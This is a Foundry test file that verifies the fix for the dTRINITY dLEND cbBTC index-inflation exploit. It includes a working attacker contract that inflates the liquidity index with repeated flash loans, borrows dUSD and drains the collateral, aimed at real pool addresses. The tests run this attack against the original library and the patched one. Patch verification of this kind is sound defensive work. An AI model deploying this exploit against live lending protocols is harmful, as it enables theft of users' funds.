// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.23;

import "forge-std/Test.sol";

// Patch verification for the dTRINITY dLEND cbBTC index inflation (March 2026).
//
// The fix (patch/fix.diff) is the one dTRINITY shipped after the incident:
// FlashLoanLogic._handleFlashLoanRepayment no longer calls cumulateToLiquidityIndex();
// the whole flash-loan premium is booked to accruedToTreasury instead. The premium a
// borrower pays is unchanged, but it can no longer move the reserve's liquidity index,
// so a 1-wei aToken supply can no longer be credited with a 5 bps premium.
//
// FlashLoanLogic is an external library (0x8d369c2f…7688) that L2Pool delegatecalls.
// patch/runtime/<address>.hex is patch/src/… compiled with the library's verified
// settings and linked to the same BorrowLogic (patch/build-runtime.py, which also checks
// that the unpatched source recompiles byte-identical to the on-chain library and that the
// patched runtime equals the fixed library dTRINITY deployed at 0xc203e16f…a141, apart from
// the self-address and metadata). The test etches it over the original library.
//
// Run offline: _shared/run_poc.sh 2026-03-dTRINITYdLEND_exp --match-path test/dTRINITYdLEND_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function scaledBalanceOf(address) external view returns (uint256);
}

struct ReserveData {
    uint256 configuration;
    uint128 liquidityIndex;
    uint128 currentLiquidityRate;
    uint128 variableBorrowIndex;
    uint128 currentVariableBorrowRate;
    uint128 currentStableBorrowRate;
    uint40 lastUpdateTimestamp;
    uint16 id;
    address aTokenAddress;
    address stableDebtTokenAddress;
    address variableDebtTokenAddress;
    address interestRateStrategyAddress;
    uint128 accruedToTreasury;
    uint128 unbacked;
    uint128 isolationModeTotalDebt;
}

interface IDLendPool {
    function deposit(address asset, uint256 amount, address onBehalfOf, uint16 referralCode) external;
    function withdraw(address asset, uint256 amount, address to) external returns (uint256);
    function borrow(address asset, uint256 amount, uint256 interestRateMode, uint16 referralCode, address onBehalfOf)
        external;
    function setUserUseReserveAsCollateral(address asset, bool useAsCollateral) external;
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata interestRateModes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
    function getReserveNormalizedIncome(address asset) external view returns (uint256);
    function getReserveNormalizedVariableDebt(address asset) external view returns (uint256);
    function getReserveData(address asset) external view returns (ReserveData memory);
}

IDLendPool constant POOL = IDLendPool(0x6598DaD18Bda89A0E58A1F427c8CeBc0dE90F153);
IERC20Min constant CBBTC = IERC20Min(0xcbB7C0000aB88B473b1f5aFd9ef808440eed33Bf);
IERC20Min constant DUSD = IERC20Min(0x07fFf99e1664d9B116fbC158c0E99785F81cA236);
address constant A_CBBTC = 0x504D0Eacbf9ea5645A8A9da1b15f3708A5483AcC;
address constant FLASH_LOAN_LOGIC = 0x8D369C2F439de8475e095940B081e067859b7688;
uint256 constant ONCHAIN_INDEX_AFTER = 6226621999999999999999999979728276;
uint256 constant COLLATERAL = 772101004; // 7.72101004 cbBTC
uint256 constant BORROW = 257328632216555425511184; // 257,328.63 dUSD

/// The attack from test/dTRINITYdLEND_exp.sol (testNetCostIsZero), moved into its own
/// contract so the same steps can run against both versions of FlashLoanLogic.
contract DLendAttacker {
    uint256 public flashes;

    function approveAll() external {
        CBBTC.approve(address(POOL), type(uint256).max);
    }

    /// Steps 1-3: leave one scaled unit, donate 0.8 cbBTC, then flash-loan the aToken's
    /// whole cbBTC balance until the index reaches the on-chain value (max 400 loans).
    function inflate() external {
        POOL.deposit(address(CBBTC), 100, address(this), 0);
        POOL.withdraw(address(CBBTC), 99, address(this));
        CBBTC.transfer(A_CBBTC, 8e7);
        for (uint256 i = 0; i < 400; i++) {
            if (POOL.getReserveNormalizedIncome(address(CBBTC)) >= ONCHAIN_INDEX_AFTER) break;
            _flash(CBBTC.balanceOf(A_CBBTC));
            flashes++;
        }
    }

    function borrowDUSD() external {
        POOL.deposit(address(CBBTC), COLLATERAL, address(this), 0);
        POOL.setUserUseReserveAsCollateral(address(CBBTC), true);
        POOL.borrow(address(DUSD), BORROW, 2, 0, address(this));
    }

    function withdrawCollateral() external {
        POOL.withdraw(address(CBBTC), COLLATERAL, address(this));
    }

    /// The historical withdraw/deposit loops that take the cbBTC back out.
    function drain(uint256 pairs, uint256 first, uint256 last) external {
        POOL.deposit(address(CBBTC), first, address(this), 0);
        for (uint256 i = 0; i < pairs; i++) {
            POOL.withdraw(address(CBBTC), 9339930, address(this));
            POOL.deposit(address(CBBTC), 3175576, address(this), 0);
        }
        POOL.withdraw(address(CBBTC), last, address(this));
    }

    function _flash(uint256 amount) internal {
        address[] memory a = new address[](1);
        uint256[] memory amt = new uint256[](1);
        uint256[] memory m = new uint256[](1);
        a[0] = address(CBBTC);
        amt[0] = amount;
        POOL.flashLoan(address(this), a, amt, m, address(this), "", 0);
    }

    function executeOperation(address[] calldata, uint256[] calldata, uint256[] calldata, address, bytes calldata)
        external
        pure
        returns (bool)
    {
        return true;
    }
}

/// An honest flash borrower that repays principal + premium.
contract HonestFlashBorrower {
    uint256 public premiumPaid;

    function run(uint256 amount) external {
        CBBTC.approve(address(POOL), type(uint256).max);
        address[] memory a = new address[](1);
        uint256[] memory amt = new uint256[](1);
        uint256[] memory m = new uint256[](1);
        a[0] = address(CBBTC);
        amt[0] = amount;
        POOL.flashLoan(address(this), a, amt, m, address(this), "", 0);
    }

    function executeOperation(address[] calldata, uint256[] calldata amounts, uint256[] calldata premiums, address, bytes calldata)
        external
        returns (bool)
    {
        require(CBBTC.balanceOf(address(this)) >= amounts[0], "not lent");
        premiumPaid = premiums[0];
        return true;
    }
}

contract dTRINITYdLENDPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8d369c2f439de8475e095940b081e067859b7688.hex";
    uint256 constant SEED = 5e9; // 50 cbBTC working capital, as in the PoC

    DLendAttacker attacker;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 24676807); // same block as the PoC
        vm.label(address(POOL), "dLEND L2Pool");
        vm.label(FLASH_LOAN_LOGIC, "FlashLoanLogic");
        vm.label(A_CBBTC, "aCBBTC");
    }

    function _applyPatch() internal {
        vm.etch(FLASH_LOAN_LOGIC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// dUSD variable debt. scaledBalanceOf x the pool's normalized debt (the debt token's own
    /// balanceOf reads storage the sparse offline state does not hold).
    function _debt(address user) internal view returns (uint256) {
        address debtToken = POOL.getReserveData(address(DUSD)).variableDebtTokenAddress;
        return IERC20Min(debtToken).scaledBalanceOf(user) * POOL.getReserveNormalizedVariableDebt(address(DUSD)) / 1e27;
    }

    function _newAttacker() internal {
        attacker = new DLendAttacker();
        deal(address(CBBTC), address(attacker), SEED);
        attacker.approveAll();
    }

    /// Control: on the original library the attack inflates the index to the on-chain value,
    /// borrows 257,328 dUSD and takes every cbBTC back.
    function test_vulnerable_indexInflationLeavesBadDebt() public {
        _newAttacker();
        attacker.inflate();
        uint256 index = POOL.getReserveNormalizedIncome(address(CBBTC));
        emit log_named_uint("vulnerable: flash loans", attacker.flashes());
        emit log_named_uint("vulnerable: cbBTC liquidity index", index);
        assertEq(index, ONCHAIN_INDEX_AFTER, "index reaches the on-chain value");

        attacker.drain(15, 12453242, 6217042);
        attacker.borrowDUSD();
        attacker.drain(126, 12453242, 7845642);

        int256 netCb = int256(CBBTC.balanceOf(address(attacker))) - int256(SEED);
        emit log_named_int("vulnerable: attacker net cbBTC (sats)", netCb);
        emit log_named_decimal_uint("vulnerable: attacker dUSD", DUSD.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker dUSD debt", _debt(address(attacker)), 18);
        assertLt(netCb < 0 ? uint256(-netCb) : uint256(netCb), 1e6, "all cbBTC recovered");
        assertEq(DUSD.balanceOf(address(attacker)), BORROW, "dUSD kept");
        assertGe(_debt(address(attacker)), BORROW, "debt left behind with no collateral taken");
    }

    /// Patched: the same 400 flash loans leave the index at 1.0, the donation and the collateral
    /// cannot be withdrawn again, and the 257,328 dUSD is an ordinary loan backed by 7.72 cbBTC
    /// that the attacker cannot take back.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _newAttacker();
        uint256 indexBefore = POOL.getReserveNormalizedIncome(address(CBBTC));
        uint256 treasuryBefore = POOL.getReserveData(address(CBBTC)).accruedToTreasury;

        attacker.inflate();
        uint256 index = POOL.getReserveNormalizedIncome(address(CBBTC));
        uint256 treasuryAfter = POOL.getReserveData(address(CBBTC)).accruedToTreasury;
        emit log_named_uint("patched: flash loans", attacker.flashes());
        emit log_named_uint("patched: cbBTC liquidity index", index);
        emit log_named_uint("patched: premiums booked to treasury (scaled sats)", treasuryAfter - treasuryBefore);
        assertEq(attacker.flashes(), 400, "loop never reaches the target index");
        assertEq(index, indexBefore, "premiums no longer move the index");
        assertGt(treasuryAfter, treasuryBefore, "premiums still collected, by the treasury");

        // tx1's drain: the attacker's 1 wei of aCBBTC is worth 1 wei, so the donation stays.
        vm.expectRevert(bytes("32")); // NOT_ENOUGH_AVAILABLE_USER_BALANCE
        attacker.drain(15, 12453242, 6217042);

        // tx2: at an honest index the borrow is an ordinary loan against 7.72 cbBTC ...
        attacker.borrowDUSD();
        // ... tx2's drain loop no longer works: its first deposit now hits the reserve's supply cap
        // (the premiums sit in the treasury's balance), ...
        vm.expectRevert(bytes("51")); // SUPPLY_CAP_EXCEEDED
        attacker.drain(126, 12453242, 7845642);
        // ... and taking the collateral back directly trips the health-factor check.
        vm.expectRevert(bytes("35")); // HEALTH_FACTOR_LOWER_THAN_LIQUIDATION_THRESHOLD
        attacker.withdrawCollateral();

        int256 netCb = int256(CBBTC.balanceOf(address(attacker))) - int256(SEED);
        uint256 aBal = IERC20Min(A_CBBTC).balanceOf(address(attacker));
        emit log_named_int("patched: attacker net cbBTC (sats)", netCb);
        emit log_named_uint("patched: attacker aCBBTC collateral (sats)", aBal);
        emit log_named_decimal_uint("patched: attacker dUSD debt", _debt(address(attacker)), 18);
        assertLe(netCb, -int256(COLLATERAL + 8e7), "attacker pays the collateral and loses the donation");
        assertGe(aBal, COLLATERAL, "7.72 cbBTC of collateral stays locked in the pool");
    }

    /// Patched: flash loans still work and still cost 5 bps; the premium goes to the treasury,
    /// the index does not move, and a supplier withdraws exactly what she deposited.
    function test_patched_flashLoanPremiumGoesToTreasury() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(CBBTC), alice, 1e8);
        vm.startPrank(alice);
        CBBTC.approve(address(POOL), type(uint256).max);
        POOL.deposit(address(CBBTC), 1e8, alice, 0);
        vm.stopPrank();

        HonestFlashBorrower fb = new HonestFlashBorrower();
        deal(address(CBBTC), address(fb), 1e6); // enough for the premium
        uint256 indexBefore = POOL.getReserveNormalizedIncome(address(CBBTC));
        uint256 treasuryBefore = POOL.getReserveData(address(CBBTC)).accruedToTreasury;
        uint256 cashBefore = CBBTC.balanceOf(A_CBBTC);

        fb.run(5e7); // flash 0.5 cbBTC

        uint256 premium = fb.premiumPaid();
        emit log_named_uint("premium paid (sats)", premium);
        assertEq(premium, 25000, "5 bps of 0.5 cbBTC");
        assertEq(CBBTC.balanceOf(address(fb)), 1e6 - premium, "borrower paid principal + premium");
        assertEq(CBBTC.balanceOf(A_CBBTC), cashBefore + premium, "premium stays in the reserve");
        assertEq(POOL.getReserveNormalizedIncome(address(CBBTC)), indexBefore, "index unchanged");
        assertEq(
            POOL.getReserveData(address(CBBTC)).accruedToTreasury - treasuryBefore,
            premium * 1e27 / indexBefore,
            "whole premium accrued to the treasury"
        );

        vm.prank(alice);
        uint256 out = POOL.withdraw(address(CBBTC), type(uint256).max, alice);
        assertEq(out, 1e8, "supplier withdraws her full deposit");
        assertEq(CBBTC.balanceOf(alice), 1e8);
    }
}
